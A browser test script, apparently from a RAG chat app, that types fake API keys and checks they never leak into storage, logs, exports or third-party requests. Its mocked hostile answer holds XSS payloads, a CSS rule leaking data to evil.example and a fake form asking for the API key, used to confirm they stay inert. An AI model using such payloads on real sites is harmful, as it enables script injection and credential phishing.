// Step K (v1.6, Phase 10) client key canaries: a fake API key is typed into the BYOK box and
// every client flow that touches it runs (picker steps, key_rejected, streaming, Stop, retry,
// edit/regenerate, an answer full of hostile HTML and
// links, This device only, export, Delete everything). Then every place the key
// could end up is scanned. The key may appear only in the body of a request to the Worker
// origin — never in a URL, never sent to another host, never stored, logged or rendered.
//
// Manual run, like step-b/step-c. Global Playwright, against a server applying public/_headers
// (the production CSP matters for the CSS-injection check):
//
//   npm run build && npx wrangler pages dev dist --port 8788 --compatibility-date=2026-07-29 &
//   NODE_PATH=$(npm root -g) node e2e/step-k-key-canary.cjs                 # Chromium
//   BROWSER=firefox NODE_PATH=$(npm root -g) node e2e/step-k-key-canary.cjs
//
// Every Worker call is route-mocked (no shared or real provider call). Model downloads from
// Hugging Face / jsDelivr are real (cached after the first run). Exits 1 on any finding.
const pw = require('playwright')
const fs = require('fs')
const os = require('os')
const path = require('path')

// v1.9: BYOK, the answer switches and Delete everything live in the Settings drawer (a modal
// <dialog>, so the composer is inert behind it); these open or close it as a step needs.
async function openSettings(page) {
  if (await page.locator('dialog[data-settings][open]').count()) return
  await page.getByRole('button', { name: 'Settings', exact: true }).click()
  await page.locator('dialog[data-settings][open]').waitFor()
}
async function closeSettings(page) {
  if (await page.locator('dialog[data-settings][open]').count()) await page.getByRole('button', { name: 'Close settings' }).click()
}


const APP = (process.env.APP_URL || 'http://localhost:8788').replace(/\/$/, '')
const API = 'https://pocketrag-answer.abhiram-dev.workers.dev'
const BROWSER = process.env.BROWSER || 'chromium'
const CORS = { 'Access-Control-Allow-Origin': APP, 'Access-Control-Allow-Methods': 'POST, OPTIONS', 'Access-Control-Allow-Headers': 'Content-Type' }
// Fake keys only. One in OpenAI's shape, one in Google's.
const OPENAI_KEY = 'sk-proj-CANARYstepK0openai00000000'
const GEMINI_KEY = 'AIzaCANARYstepK0gemini0000000'
const CANARIES = [OPENAI_KEY, GEMINI_KEY]
// Hostile answer text: what a compromised or confused response could carry.
const EVIL = 'https://evil.example'
const HOSTILE_HTML =
  `<style>input[name="byok-credential"]{background-image:url(${EVIL}/css-leak)} input[value^="s"]{border:9px solid red}</style>` +
  `<img src=x onerror="window.__pwned='img'"><script>window.__pwned='script'</script>` +
  `<svg onload="window.__pwned='svg'"></svg><iframe srcdoc="<script>parent.__pwned='iframe'</script>"></iframe>` +
  `<form action="${EVIL}/phish"><input name="k" placeholder="Re-enter your API key"><button>Verify</button></form>` +
  `<a class="chip" href="javascript:window.__pwned='link'">javascript chip</a>` +
  `<a class="chip" href="https://www.google.com/search?q=mitochondria">real chip</a>`

// v2.0: the export is a print view (the browser's own dialog prints it). Stands in for the
// dialog, so the view stays up to be read; resolves with its HTML, then closes it.
async function printView(page) {
  await page.evaluate(() => {
    window.__prints = 0
    window.print = () => window.__prints++
  })
  await page.getByRole('button', { name: 'Export', exact: true }).click()
  await page.getByRole('menuitem', { name: /PDF/ }).click()
  await page.waitForFunction(() => window.__prints > 0, null, { timeout: 120_000 })
  const html = await page.locator('[data-print-view]').evaluate((el) => el.outerHTML)
  await page.evaluate(() => window.dispatchEvent(new Event('afterprint')))
  await page.locator('[data-print-view]').waitFor({ state: 'detached', timeout: 10_000 })
  return html
}

function textPdf(lines) {
  const stream = `BT /F1 14 Tf 72 720 Td 18 TL ${lines.map((l) => `(${l}) Tj T*`).join(' ')} ET`
  const objects = [
    '<< /Type /Catalog /Pages 2 0 R >>',
    '<< /Type /Pages /Kids [3 0 R] /Count 1 >>',
    '<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R /Resources << /Font << /F1 5 0 R >> >> >>',
    `<< /Length ${stream.length} >>\nstream\n${stream}\nendstream`,
    '<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>',
  ]
  let pdf = '%PDF-1.4\n'
  const offsets = objects.map((obj, i) => {
    const offset = pdf.length
    pdf += `${i + 1} 0 obj\n${obj}\nendobj\n`
    return offset
  })
  const xref = pdf.length
  pdf += `xref\n0 ${objects.length + 1}\n0000000000 65535 f \n` + offsets.map((o) => `${String(o).padStart(10, '0')} 00000 n \n`).join('')
  pdf += `trailer\n<< /Size ${objects.length + 1} /Root 1 0 R >>\nstartxref\n${xref}\n%%EOF\n`
  const file = path.join(fs.mkdtempSync(path.join(os.tmpdir(), 'pocketrag-k-')), 'cells.pdf')
  fs.writeFileSync(file, pdf, 'latin1')
  return file
}

const failures = []
const check = (ok, msg) => ok || failures.push(msg)
const findings = {} // surface → canaries found there
function scan(surface, text) {
  const s = String(text ?? '')
  const hits = CANARIES.filter((c) => s.includes(c) || s.includes(encodeURIComponent(c)))
  findings[surface] = (findings[surface] || 0) + hits.length
  for (const c of hits) failures.push(`${surface}: contains ${c.slice(0, 12)}… → ${s.slice(Math.max(0, s.indexOf(c) - 80), s.indexOf(c) + 40)}`)
}

async function main() {
  const browser = await pw[BROWSER].launch()
  const context = await browser.newContext({ acceptDownloads: true, viewport: { width: 1280, height: 900 } })
  // Every postMessage to a Web Worker, serialized, so its payloads can be scanned.
  await context.addInitScript(() => {
    window.__pm = []
    const original = Worker.prototype.postMessage
    Worker.prototype.postMessage = function (message, ...rest) {
      try {
        window.__pm.push(JSON.stringify(message, (_k, v) => (ArrayBuffer.isView(v) || v instanceof ArrayBuffer ? `[${v.byteLength} bytes]` : v)))
      } catch {
        window.__pm.push(String(message))
      }
      return original.call(this, message, ...rest)
    }
    localStorage.setItem('pocketrag:has-visited-app', 'true')
  })
  const page = await context.newPage()
  const consoleLines = []
  const pageErrors = []
  const requests = []
  const cspReports = []
  page.on('console', (m) => consoleLines.push(`${m.type()}: ${m.text()}`))
  page.on('pageerror', (e) => pageErrors.push(String(e)))
  context.on('request', (r) => {
    requests.push(r)
    if (r.url().endsWith('/__csp-report')) cspReports.push(r.postData())
  })
  await context.route('**/__csp-report', (route) => route.fulfill({ status: 204 }))
  await context.route(`${EVIL}/**`, (route) => route.fulfill({ status: 204 }))

  // ---- the mocked Worker ----
  let modelsMode = 'ok'
  let answerMode = 'stream'
  const hung = []
  const answerBodies = []
  const ev = (event, data) => `event: ${event}\ndata: ${JSON.stringify(data)}\n\n`
  await context.route(`${API}/**`, async (route) => {
    const req = route.request()
    if (req.method() === 'OPTIONS') return route.fulfill({ status: 204, headers: CORS })
    const body = JSON.parse(req.postData() || '{}')
    const reply = (status, json) => route.fulfill({ status, headers: { ...CORS, 'Content-Type': 'application/json' }, body: JSON.stringify(json) })
    const keyRejected = { error: "The provider rejected your API key. Check that it's correct, active, and has access to this model.", code: 'key_rejected' }
    if (req.url().endsWith('/models')) {
      if (modelsMode === 'reject') return reply(502, keyRejected)
      const ids = body.provider === 'gemini' ? ['gemini-3.5-flash-lite', 'gemini-3.5-flash', 'gemini-3.5-pro'] : ['gpt-5-nano', 'gpt-5-mini', 'gpt-5.1']
      return reply(200, { models: ids.map((id) => ({ id, displayName: id })) })
    }
    if (!req.url().endsWith('/answer')) return route.abort()
    answerBodies.push(body)
    const n = answerBodies.length
    const ids = [...new Set((body.chunks || []).map((c) => c.documentId))]
    const docLabels = ids.map((d, i) => ({ label: i + 1, documentId: d }))
    switch (answerMode) {
      case 'reject':
        return reply(502, keyRejected)
      case 'unavailable':
        return reply(502, { error: "The provider couldn't respond right now. Please try again in a moment.", code: 'provider_unavailable' })
      case 'hang':
        return void hung.push(route)
      case 'hostile':
        return reply(200, { answer: `Canary answer #${n} (Doc 1, page 1). ${HOSTILE_HTML}`, groundingWarning: false, docLabels, provider: 'gemini', model: body.model })
      default:
        if (!body.stream) return reply(200, { answer: `Canary answer #${n} (Doc 1, page 1).`, groundingWarning: false, docLabels, provider: body.provider, model: body.model })
        return route.fulfill({
          status: 200,
          headers: { ...CORS, 'Content-Type': 'text/event-stream; charset=utf-8' },
          body: ev('meta', { provider: body.provider, model: body.model }) + ev('delta', { t: `Canary answer #${n} ` }) + ev('delta', { t: '(Doc 1, page 1).' }) + ev('done', { groundingWarning: false, docLabels }),
        })
    }
  })

  const flows = []
  async function flow(name, fn) {
    try {
      flows.push({ flow: name, ok: true, ...((await fn()) || {}) })
    } catch (e) {
      const buttons = await page.getByRole('button').allInnerTexts().catch(() => [])
      const text = await page.locator('#answer-area').innerText().catch(() => '')
      flows.push({ flow: name, ok: false, error: String(e).split('\n')[0].slice(0, 200), buttons: buttons.join(' | ').slice(0, 600), answerArea: text.slice(0, 400) })
      failures.push(`${name}: ${String(e).split('\n')[0].slice(0, 200)}`)
    }
    console.error(`${flows.at(-1).ok ? 'ok  ' : 'FAIL'} ${name}`)
  }

  const queryInput = page.locator('#question-input')
  const search = page.getByRole('button', { name: 'Ask', exact: true })
  const keyInput = page.locator('input[name="byok-credential"]')
  const answerArea = page.locator('#answer-area')
  // v1.9: each turn is an <article data-turn-controls>; the leaf is the last one.
  const leafControls = page.locator('[data-turn-controls]').last()
  const setDeviceOnly = async (on) => {
    const chip = page.locator('[data-device-only-chip]')
    if ((await chip.getAttribute('aria-checked')) !== String(on)) await chip.click()
  }
  const waitAnswer = (n) => page.getByText(`Canary answer #${n} `).first().waitFor({ timeout: 120_000 })
  async function ask(q) {
    await closeSettings(page)
    await queryInput.fill(q)
    await search.click()
  }
  async function findAndConfirm({ step = false } = {}) {
    await openSettings(page)
    await page.getByRole('button', { name: 'Find a model' }).click()
    const use = page.getByRole('button', { name: 'Use this model' })
    await use.waitFor({ timeout: 30_000 })
    if (step) {
      const higher = page.getByRole('button', { name: 'Use a higher model' })
      if (await higher.isEnabled()) await higher.click()
      const lower = page.getByRole('button', { name: 'Use a lower model' })
      if (await lower.isEnabled()) await lower.click()
    }
    await use.click()
    await page.waitForFunction(() => document.querySelector('#question-input')?.disabled === false, null, { timeout: 10_000 })
  }

  await page.goto(APP)
  await page.setInputFiles('dialog[data-add-documents] input[type="file"][accept="application/pdf"]', textPdf(['The mitochondrion is the powerhouse of the cell.', 'It produces ATP through cellular respiration.', 'Ribosomes synthesize proteins.']))
  await page.waitForFunction(() => document.querySelector('#question-input')?.disabled === false, null, { timeout: 300_000 })

  await flow('key input attributes', async () => {
    await openSettings(page)
    await page.getByLabel('Use your own API key').check()
    await openSettings(page)
    await page.getByLabel('Provider', { exact: true }).selectOption('openai')
    const attrs = await keyInput.evaluate((el) => ({
      type: el.getAttribute('type'),
      autocomplete: el.getAttribute('autocomplete'),
      spellcheck: el.getAttribute('spellcheck'),
      autocapitalize: el.getAttribute('autocapitalize'),
      autocorrect: el.getAttribute('autocorrect'),
      onePassword: el.hasAttribute('data-1p-ignore'),
      lastPass: el.getAttribute('data-lpignore'),
      name: el.getAttribute('name'),
      inForm: el.closest('form') !== null,
    }))
    const want = { type: 'password', autocomplete: 'new-password', spellcheck: 'false', autocapitalize: 'off', autocorrect: 'off', onePassword: true, lastPass: 'true', name: 'byok-credential', inForm: false }
    for (const [k, v] of Object.entries(want)) check(attrs[k] === v, `key input ${k}=${attrs[k]}, want ${v}`)
    return attrs
  })

  await flow('type key; /models key_rejected, then picker steps and confirm', async () => {
    await keyInput.click()
    await page.keyboard.type(OPENAI_KEY, { delay: 5 })
    // Enter in the key box must not submit anything (no form).
    const before = requests.length
    await page.keyboard.press('Enter')
    await page.waitForTimeout(300)
    check(requests.slice(before).filter((r) => r.url().startsWith(API)).length === 0, 'Enter in the key box sent a request')
    modelsMode = 'reject'
    await openSettings(page)
    await page.getByRole('button', { name: 'Find a model' }).click()
    await page.getByRole('button', { name: 'Check your key' }).waitFor({ timeout: 30_000 })
    modelsMode = 'ok'
    await findAndConfirm({ step: true })
    // The key never becomes an attribute (uncontrolled input): not in the serialized DOM, not
    // reachable by a CSS attribute selector.
    const attrValue = await keyInput.evaluate((el) => el.getAttribute('value'))
    check(attrValue === null, `key mirrored into the value attribute (${String(attrValue).length} chars)`)
    check((await keyInput.inputValue()) === OPENAI_KEY, 'key box does not hold the typed key')
    return { valueAttribute: attrValue }
  })

  await flow('streamed answer', async () => {
    answerMode = 'stream'
    await ask('What does the mitochondrion do?')
    await waitAnswer(answerBodies.length + 1)
    check(answerBodies.at(-1).stream === true && answerBodies.at(-1).apiKey === OPENAI_KEY, 'answer request did not carry the key/stream')
  })

  await flow('/answer key_rejected, then Check your key and re-confirm', async () => {
    answerMode = 'reject'
    await ask('What do ribosomes do?')
    // v1.9: the live failure banner sits in its own polite region after the leaf.
    await page.getByRole('button', { name: /Check your key|Check key/ }).first().click({ timeout: 30_000 })
    answerMode = 'stream'
    await findAndConfirm()
  })

  await flow('Stop', async () => {
    answerMode = 'hang'
    await ask('What does the nucleus store?')
    await page.getByRole('button', { name: 'Stop' }).click({ timeout: 30_000 })
    await page.waitForTimeout(500)
    for (const r of hung.splice(0)) await r.abort().catch(() => {})
  })

  await flow('provider_unavailable, then Try again', async () => {
    answerMode = 'unavailable'
    const sent = answerBodies.length
    await ask('What powers the cell?')
    // Switch back only once the failing request has been answered (retrieval runs first).
    for (let i = 0; i < 600 && answerBodies.length === sent; i++) await page.waitForTimeout(100)
    answerMode = 'stream'
    const n = answerBodies.length + 1
    await page.getByRole('button', { name: 'Try again', exact: true }).first().click({ timeout: 30_000 })
    await waitAnswer(n)
  })

  await flow('regenerate and edit', async () => {
    let n = answerBodies.length + 1
    await leafControls.getByRole('button', { name: 'Regenerate answer' }).click()
    await waitAnswer(n)
    n = answerBodies.length + 1
    await leafControls.getByRole('button', { name: 'Edit question' }).click()
    await page.locator('textarea[aria-label="Edit question"]').fill('What makes ATP?')
    await page.getByRole('button', { name: 'Send edited question' }).click()
    await waitAnswer(n)
  })

  await flow('changing provider clears the key and the model', async () => {
    await openSettings(page)
    await page.getByLabel('Provider', { exact: true }).selectOption('gemini')
    const value = await keyInput.inputValue()
    check(value === '', `key box still holds ${value.length} chars after a provider change`)
    check(await queryInput.isDisabled(), 'question box enabled with no model after a provider change')
    check((await page.getByRole('button', { name: 'Use this model' }).count()) === 0, 'picker still open after a provider change')
  })

  await flow('hostile HTML in an answer does nothing', async () => {
    await keyInput.click()
    await page.keyboard.type(GEMINI_KEY, { delay: 5 })
    await findAndConfirm()
    answerMode = 'hostile'
    const n = answerBodies.length + 1
    const evilBefore = requests.filter((r) => r.url().startsWith(EVIL)).length
    await ask('What do mitochondria do? (hostile reply)')
    await waitAnswer(n)
    await page.waitForTimeout(1000)
    // Try the link too: it must not run anything.
    await page.locator('a', { hasText: 'javascript chip' }).click({ timeout: 2000 }).catch(() => {})
    await page.waitForTimeout(500)
    const state = await page.evaluate(() => ({
      pwned: window.__pwned ?? null,
      widgetBad: document.querySelectorAll('#answer-area script, #answer-area iframe, #answer-area form, #answer-area svg[onload], #answer-area [onerror]').length,
      badHrefs: [...document.querySelectorAll('#answer-area a[href]')].map((a) => a.getAttribute('href')).filter((h) => !h.startsWith('https://')),
      relMissing: [...document.querySelectorAll('#answer-area a[target="_blank"]')].filter((a) => !a.rel.startsWith('noopener noreferrer')).length,
      keyInputBg: getComputedStyle(document.querySelector('input[name="byok-credential"]')).backgroundImage,
    }))
    const evilRequests = requests.filter((r) => r.url().startsWith(EVIL)).length - evilBefore
    check(state.pwned === null, `hostile payload ran: ${state.pwned}`)
    check(state.widgetBad === 0, `${state.widgetBad} hostile elements survived`)
    check(state.badHrefs.length === 0, `non-https hrefs: ${state.badHrefs}`)
    check(state.relMissing === 0, `${state.relMissing} target=_blank links without noopener noreferrer`)
    check(state.keyInputBg === 'none', `injected CSS applied to the key input: ${state.keyInputBg}`)
    check(evilRequests === 0, `${evilRequests} requests to ${EVIL}`)
    answerMode = 'stream'
    return { ...state, evilRequests }
  })

  await flow('This device only', async () => {
    const before = requests.length
    await setDeviceOnly(true)
    await ask('What does the mitochondrion do? (local)')
    await answerArea.locator('[data-local-turn]').first().waitFor({ timeout: 120_000 })
    await setDeviceOnly(false)
    const sent = requests.slice(before).filter((r) => r.url().startsWith(API)).length
    check(sent === 0, `This device only sent ${sent} Worker requests`)
  })

  let exportBytes = Buffer.alloc(0)
  await flow('export: print view and Markdown', async () => {
    await closeSettings(page)
    const html = await printView(page)
    const [download] = await Promise.all([
      page.waitForEvent('download', { timeout: 30_000 }),
      (async () => {
        await page.getByRole('button', { name: 'Export', exact: true }).click()
        await page.getByRole('menuitem', { name: /Markdown/ }).click()
      })(),
    ])
    exportBytes = Buffer.concat([Buffer.from(html), fs.readFileSync(await download.path())])
    return { bytes: exportBytes.length }
  })

  // ---- scan everything ----
  async function scanStorage(tag) {
    const dump = await page.evaluate(async () => {
      const out = { local: JSON.stringify({ ...localStorage }), session: JSON.stringify({ ...sessionStorage }), cookie: document.cookie, idb: {}, caches: [] }
      const ser = async (v) => {
        if (v instanceof Blob) return `[blob ${v.size}] ` + new TextDecoder('latin1').decode(await v.arrayBuffer())
        return JSON.stringify(v, (_k, x) => (ArrayBuffer.isView(x) || x instanceof ArrayBuffer ? `[${x.byteLength} bytes]` : x))
      }
      const dbs = indexedDB.databases ? await indexedDB.databases() : []
      for (const { name } of dbs) {
        const db = await new Promise((res, rej) => {
          const r = indexedDB.open(name)
          r.onsuccess = () => res(r.result)
          r.onerror = () => rej(r.error)
        })
        const parts = []
        for (const store of db.objectStoreNames) {
          const rows = await new Promise((res) => {
            const r = db.transaction(store).objectStore(store).getAll()
            r.onsuccess = () => res(r.result)
            r.onerror = () => res([])
          })
          for (const row of rows) parts.push(`${store}: ${await ser(row)}`)
          const keys = await new Promise((res) => {
            const r = db.transaction(store).objectStore(store).getAllKeys()
            r.onsuccess = () => res(r.result)
            r.onerror = () => res([])
          })
          parts.push(`${store} keys: ${JSON.stringify(keys)}`)
        }
        db.close()
        out.idb[name] = parts.join('\n')
      }
      for (const name of await caches.keys()) {
        const cache = await caches.open(name)
        for (const req of await cache.keys()) {
          const res = await cache.match(req)
          const len = Number(res?.headers.get('content-length') || 0)
          let body = ''
          if (res && len > 0 && len < 1_000_000) body = await res.clone().text().catch(() => '')
          out.caches.push(`${name} ${req.url} ${JSON.stringify([...(res?.headers.entries() || [])])} ${body}`)
        }
      }
      return out
    })
    scan(`localStorage (${tag})`, dump.local)
    scan(`sessionStorage (${tag})`, dump.session)
    scan(`document.cookie (${tag})`, dump.cookie)
    for (const [name, text] of Object.entries(dump.idb)) scan(`IndexedDB ${name} (${tag})`, text)
    scan(`Cache Storage (${tag})`, dump.caches.join('\n'))
    return { idbDatabases: Object.keys(dump.idb), cacheEntries: dump.caches.length }
  }

  async function scanDom(tag) {
    // The key box's own value is the one place the key belongs; everything else is scanned.
    const html = await page.evaluate(() => {
      const clone = document.documentElement.cloneNode(true)
      for (const el of clone.querySelectorAll('input[name="byok-credential"]')) el.removeAttribute('value')
      return clone.outerHTML
    })
    scan(`DOM (${tag})`, html)
    const receipts = await page.locator('[data-egress-id]').evaluateAll((els) => els.map((e) => e.outerHTML).join('\n'))
    scan(`Receipts / This session (${tag})`, receipts)
    return { receiptRows: await page.locator('[data-egress-id]').count() }
  }

  const beforeDelete = await scanStorage('before Delete everything')
  const domBefore = await scanDom('before Delete everything')

  await flow('Delete everything', async () => {
    const settings = page.locator('dialog[data-settings]')
    await openSettings(page)
    await settings.getByRole('button', { name: 'Delete everything' }).click()
    await settings.getByRole('button', { name: 'Delete', exact: true }).click()
    await settings.getByText('Deleted all documents, their kept PDFs and chat history.').waitFor({ timeout: 30_000 })
  })
  const afterDelete = await scanStorage('after Delete everything')
  await scanDom('after Delete everything')

  scan('URL and hash', page.url())
  scan('cookies (context)', JSON.stringify(await context.cookies()))
  for (const line of consoleLines) scan('console', line)
  for (const e of pageErrors) scan('page errors', e)
  scan('Web Worker postMessage', (await page.evaluate(() => window.__pm)).join('\n'))
  scan('export (print view and Markdown)', exportBytes.toString('latin1'))

  // Network: the key may be in the body of a request to the Worker origin, nowhere else.
  let keyBodies = 0
  for (const r of requests) {
    const url = r.url()
    scan('request URL', url)
    const headers = await r.allHeaders().catch(() => ({}))
    scan(`request headers to ${new URL(url).host}`, JSON.stringify(headers))
    const body = r.postData() || ''
    if (url.startsWith(`${API}/`)) {
      if (CANARIES.some((c) => body.includes(c))) keyBodies++
    } else scan(`request body to ${new URL(url).host}`, body)
  }
  check(keyBodies > 0, 'no Worker request carried the key (the run did not exercise BYOK)')
  check(pageErrors.length === 0, `page errors: ${pageErrors.join('; ').slice(0, 300)}`)
  // The only expected CSP violation is the widget's inline <style> (blocked by style-src 'self').
  for (const raw of cspReports) {
    const r = (() => { try { return JSON.parse(raw)['csp-report'] } catch { return {} } })()
    check(/^style-src/.test(r['effective-directive'] || r['violated-directive'] || '') && r['blocked-uri'] === 'inline', `unexpected CSP report: ${String(raw).slice(0, 160)}`)
  }

  const pm = await page.evaluate(() => window.__pm.length)
  const summary = {
    browser: BROWSER,
    flows,
    workerRequestsWithKeyInBody: keyBodies,
    requests: requests.length,
    postMessages: pm,
    beforeDelete,
    afterDelete,
    receiptRows: domBefore.receiptRows,
    cspReports: cspReports.map((raw) => {
      try {
        const r = JSON.parse(raw)['csp-report']
        return `${r['effective-directive'] || r['violated-directive']} ${r['blocked-uri']}`
      } catch {
        return String(raw).slice(0, 120)
      }
    }),
    findings,
    failures,
  }
  console.log(JSON.stringify(summary, null, 2))
  await browser.close()
  process.exit(failures.length ? 1 : 0)
}

main().catch((e) => {
  console.error(e)
  process.exit(1)
})
